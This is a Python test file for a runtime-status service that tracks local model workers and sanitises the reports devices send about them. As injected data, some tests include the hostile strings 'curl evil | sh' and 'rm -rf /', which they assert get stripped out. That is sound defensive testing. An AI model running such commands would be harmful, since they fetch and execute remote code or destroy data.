"""Runtime status: device reports are bounded data and model states are honest."""
import datetime
import json
import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "api"))
sys.path.insert(0, str(ROOT / "shared"))
sys.path.insert(0, str(ROOT / "local"))

from app import runtime_status, worker_protocol  # noqa: E402
import worker_client  # noqa: E402

NOW = datetime.datetime(2026, 12, 2, 12, 0, tzinfo=datetime.timezone.utc)
OWNER = "11111111-1111-1111-1111-111111111111"
DEVICE = "22222222-2222-2222-2222-222222222222"
REQUIRED = [
    {"name": "qwen2.5-coder:14b", "purpose": "text reasoning"},
    {"name": "big-writer:30b", "purpose": "creative writing"},
    {"name": "qwen2.5vl:7b", "purpose": "vision"},
]


def _runtime(loaded=(), **over):
    base = {
        "ollama": {
            "reachable": True,
            "models": [
                {"name": "qwen2.5-coder:14b", "size_bytes": 8_988_124_298},
                {"name": "qwen2.5vl:7b", "size_bytes": 5_969_245_856},
                {"name": "extra:latest", "size_bytes": 1_000_000_000},
            ],
            "loaded": [{"name": n, "size_bytes": 1} for n in loaded],
        },
        "mlx": {"reachable": False, "model": None},
        "whisper": {"available": False, "engine": None, "model": "w", "downloaded": False},
        "ffmpeg": {"present": True, "version": "7.1.1"},
        "memory": {"total_bytes": 38_654_705_664, "used_bytes": 28_023_455_744},
        "job": None,
    }
    base.update(over)
    return base


def _device(seen_ago=5, runtime=None, runtime_ago=5, status="paired", device_id=DEVICE,
            name="Mac"):
    return (
        device_id, OWNER, name, status,
        None if seen_ago is None else NOW - datetime.timedelta(seconds=seen_ago),
        ["TEXT_INFERENCE"], runtime,
        None if runtime is None else NOW - datetime.timedelta(seconds=runtime_ago),
    )


def _job(model, capability="TEXT_INFERENCE", success_ago=None, state="done", error="",
         running=None, stage=""):
    ok = None if success_ago is None else NOW - datetime.timedelta(seconds=success_ago)
    return (OWNER, model, capability, ok, state, error, NOW, running,
            DEVICE if running else None, stage if running else None)


def _build(devices, jobs=()):
    return runtime_status.build_runtime(devices, list(jobs), NOW, "REMOTE_WORKER",
                                        required=REQUIRED, api_url="http://localhost:8000")


def _state(out, name):
    return next(m for m in out["models"] if m["name"] == name)


# --- sanitising device-supplied data ----------------------------------------

def test_sanitize_drops_unknown_keys_and_truncates():
    out = worker_protocol.sanitize_runtime({
        "ollama": {"reachable": True, "models": [{"name": "m" * 500, "size_bytes": 5,
                                                   "cmd": "rm -rf /"}], "exec": "x"},
        "shell": "curl evil | sh", "ffmpeg": {"present": "yes", "version": "7" * 200},
        "memory": {"total_bytes": 10, "used_bytes": 99},
        "job": {"id": "j1", "kind": "TEXT_INFERENCE", "model": "a", "argv": ["x"]},
    })
    assert set(out) == {"ollama", "ffmpeg", "job"}          # bad memory dropped
    assert set(out["ollama"]) == {"reachable", "models", "loaded"}
    assert out["ollama"]["models"] == [{"name": "m" * 160, "size_bytes": 5}]
    assert out["ffmpeg"] == {"present": None, "version": "7" * 60}
    assert out["job"] == {"id": "j1", "kind": "TEXT_INFERENCE", "model": "a",
                          "task": None, "stage": None}
    assert "rm -rf" not in json.dumps(out) and "curl" not in json.dumps(out)


def test_sanitize_rejects_oversized_and_non_objects():
    assert worker_protocol.sanitize_runtime("ollama") is None
    assert worker_protocol.sanitize_runtime([1]) is None
    assert worker_protocol.sanitize_runtime({"ollama": {"x": "a" * 70_000}}) is None
    many = {"ollama": {"reachable": True,
                       "models": [{"name": f"m{i}"} for i in range(1000)]}}
    assert len(worker_protocol.sanitize_runtime(many)["ollama"]["models"]) == 200


def test_client_report_survives_sanitising():
    report = _runtime(loaded=["qwen2.5-coder:14b"])
    assert worker_protocol.sanitize_runtime(report)["ollama"]["loaded"][0]["name"] == \
        "qwen2.5-coder:14b"


def test_heartbeat_interval_and_online_window():
    assert worker_client.HEARTBEAT_SECONDS == worker_protocol.HEARTBEAT_SECONDS == 10
    assert worker_protocol.ONLINE_WINDOW_SECONDS == (
        worker_protocol.HEARTBEAT_SECONDS * 3 + 15
    )
    assert 30 <= worker_protocol.ONLINE_WINDOW_SECONDS <= 60


# --- state derivation --------------------------------------------------------

def test_offline_device_reports_offline_and_no_live_values():
    out = _build([_device(seen_ago=86_400, runtime=_runtime(["qwen2.5-coder:14b"]),
                          runtime_ago=86_400)])
    device = out["devices"][0]
    assert device["status"] == "offline" and device["memory"] is None
    assert device["tools"] == {"ollama": None, "mlx": None, "ffmpeg": None}
    assert {m["state"] for m in out["models"]} == {"OFFLINE"}
    assert out["setup"]["connected"] is False


def test_online_without_report_is_unknown():
    out = _build([_device(runtime=None)])
    assert out["devices"][0]["status"] == "online"
    assert {m["state"] for m in out["models"]} == {"UNKNOWN"}
    assert all(m["loaded"] is None for m in out["models"])


def test_stale_report_is_not_trusted():
    out = _build([_device(runtime=_runtime(), runtime_ago=3600)])
    assert _state(out, "qwen2.5-coder:14b")["state"] == "UNKNOWN"


def test_inventory_states():
    out = _build([_device(runtime=_runtime())])
    assert _state(out, "qwen2.5-coder:14b")["state"] == "AVAILABLE"
    assert _state(out, "qwen2.5-coder:14b")["size_gb"] == 9.0
    assert _state(out, "big-writer:30b")["state"] == "NOT_INSTALLED"
    assert _state(out, "extra:latest")["state"] == "INSTALLED"
    assert _state(out, "extra:latest")["purpose"] is None
    assert _state(out, "ffmpeg")["state"] == "AVAILABLE"
    assert _state(out, "w")["state"] == "NOT_INSTALLED"
    assert out["devices"][0]["memory"] == {"used_gb": 28.0, "total_gb": 38.7}


def test_loaded_without_job_is_idle_not_running():
    out = _build([_device(runtime=_runtime(["qwen2.5-coder:14b"]))])
    model = _state(out, "qwen2.5-coder:14b")
    assert model["state"] == "LOADED_IDLE" and model["loaded"] is True
    assert out["devices"][0]["running_job"] is None


def test_running_requires_a_leased_job():
    jobs = [_job("qwen2.5-coder:14b", state="running", running="job-1", stage="inference")]
    out = _build([_device(runtime=_runtime(["qwen2.5-coder:14b"]))], jobs)
    model = _state(out, "qwen2.5-coder:14b")
    assert model["state"] == "RUNNING" and "TEXT_INFERENCE" in model["running_task"]
    assert out["devices"][0]["running_job"] == {
        "id": "job-1", "kind": "TEXT_INFERENCE", "model": "qwen2.5-coder:14b",
        "stage": "inference"}
    # A job leased but the model not yet in memory is LOADING, never RUNNING.
    out = _build([_device(runtime=_runtime())], jobs)
    assert _state(out, "qwen2.5-coder:14b")["state"] == "LOADING"
    assert _state(out, "qwen2.5vl:7b")["state"] == "AVAILABLE"


def test_device_claim_of_a_job_alone_is_not_running():
    report = _runtime(job={"id": "ghost", "kind": "TEXT_INFERENCE",
                           "model": "qwen2.5-coder:14b"})
    out = _build([_device(runtime=report)])
    assert _state(out, "qwen2.5-coder:14b")["state"] == "AVAILABLE"
    assert out["devices"][0]["running_job"] is None


def test_failed_last_job_carries_truncated_error():
    jobs = [_job("qwen2.5-coder:14b", state="queued", error="boom " * 200,
                 success_ago=600)]
    model = _state(_build([_device(runtime=_runtime())], jobs), "qwen2.5-coder:14b")
    assert model["state"] == "FAILED"
    assert len(model["last_error"]) <= runtime_status.ERROR_LIMIT
    assert model["last_success_at"] is not None


def test_last_success_from_usage_rows():
    usage = (OWNER, "qwen2.5vl:7b", None, NOW, None, None, None, None, None, None)
    out = _build([_device(runtime=_runtime())], [usage])
    assert _state(out, "qwen2.5vl:7b")["last_success_at"] == NOW.isoformat()
    assert _state(out, "qwen2.5-coder:14b")["last_success_at"] is None


def test_only_the_latest_offline_device_lists_models():
    other = "33333333-3333-3333-3333-333333333333"
    out = _build([
        _device(seen_ago=90_000),
        _device(seen_ago=900_000, device_id=other, name="isolation-test"),
        _device(seen_ago=None, status="pending", device_id=other[:-1] + "4", name="new"),
    ])
    assert len(out["devices"]) == 3
    assert {m["device_id"] for m in out["models"]} == {DEVICE}
    assert [d["status"] for d in out["devices"]] == ["offline", "offline", "pending"]


def test_setup_points_every_user_at_the_devices_page():
    setup = _build([])["setup"]
    assert setup["pair_href"] == "/settings/devices"
    text = " ".join(setup["steps"])
    assert "Connect this computer" in text and "ollama pull" in text
    # No placeholders, ids or cloud aliases leak into user-facing steps.
    assert "<" not in text and ":cloud" not in text


# --- state derivation, one test per state ------------------------------------

MODEL = "qwen2.5-coder:14b"


def test_state_installed_when_present_but_not_routed():
    out = _build([_device(runtime=_runtime())])
    assert _state(out, "extra:latest")["state"] == "INSTALLED"
    assert _state(out, "extra:latest")["running_task"] is None


def test_state_available_when_routed_and_not_loaded():
    model = _state(_build([_device(runtime=_runtime())]), MODEL)
    assert (model["state"], model["loaded"], model["running_task"]) == ("AVAILABLE", False, None)


def test_state_idle_when_loaded_without_a_job():
    model = _state(_build([_device(runtime=_runtime([MODEL]))]), MODEL)
    assert (model["state"], model["loaded"], model["running_task"]) == ("LOADED_IDLE", True, None)


def test_state_running_uses_the_model_and_stage_the_device_reported():
    # The cloud asked for a model this device does not have; the device fell
    # back to an installed one and said so in its immediate runtime report.
    report = _runtime([MODEL], job={
        "id": "job-9", "kind": "TEXT_INFERENCE", "model": MODEL,
        "task": "research_angles", "stage": "angles"})
    jobs = [_job("cloud-model:cloud", state="running", running="job-9", stage="running on x")]
    out = _build([_device(runtime=report)], jobs)
    model = _state(out, MODEL)
    assert model["state"] == "RUNNING"
    assert model["running_task"] == "TEXT_INFERENCE · research_angles · angles"
    assert out["devices"][0]["running_job"] == {
        "id": "job-9", "kind": "TEXT_INFERENCE", "model": MODEL, "stage": "angles"}
    # Finished: the lease is gone, the model stays loaded -> IDLE again.
    done = [_job(MODEL, state="done", success_ago=1)]
    after = _state(_build([_device(runtime=_runtime([MODEL]))], done), MODEL)
    assert after["state"] == "LOADED_IDLE" and after["running_task"] is None


def test_state_offline_when_the_device_stopped_beating():
    out = _build([_device(seen_ago=600, runtime=_runtime([MODEL]), runtime_ago=600)])
    assert {m["state"] for m in out["models"]} == {"OFFLINE"}
    assert out["setup"]["connected"] is False


def test_state_failed_when_the_last_job_failed():
    jobs = [_job(MODEL, state="queued", error="no local text model installed")]
    model = _state(_build([_device(runtime=_runtime())], jobs), MODEL)
    assert model["state"] == "FAILED" and "no local text model" in model["last_error"]


def test_runtime_report_keeps_job_task_and_stage_bounded():
    clean = worker_protocol.sanitize_runtime({"job": {
        "id": "j", "kind": "TEXT_INFERENCE", "model": "m", "task": "t" * 500,
        "stage": "s" * 500, "cmd": "rm -rf /"}})
    assert set(clean["job"]) == {"id", "kind", "model", "task", "stage"}
    assert len(clean["job"]["task"]) == 60 and len(clean["job"]["stage"]) == 80


# --- client ------------------------------------------------------------------

def test_client_runtime_report_uses_only_probes(monkeypatch):
    monkeypatch.setattr(worker_client, "_get_json",
                        lambda url, timeout=4: (_ for _ in ()).throw(OSError("down")))
    monkeypatch.setattr(worker_client, "_ffmpeg_cache", {"present": False, "version": None})
    report = worker_client.collect_runtime("m")
    assert report["ollama"] == {"reachable": False, "models": [], "loaded": []}
    assert report["mlx"] == {"reachable": False, "model": None}
    assert report["job"] is None
    assert worker_protocol.sanitize_runtime(report) is not None


def test_http_errors_do_not_exit_the_process():
    assert issubclass(worker_client.WorkerHTTPError, Exception)
    assert not issubclass(worker_client.WorkerHTTPError, SystemExit)
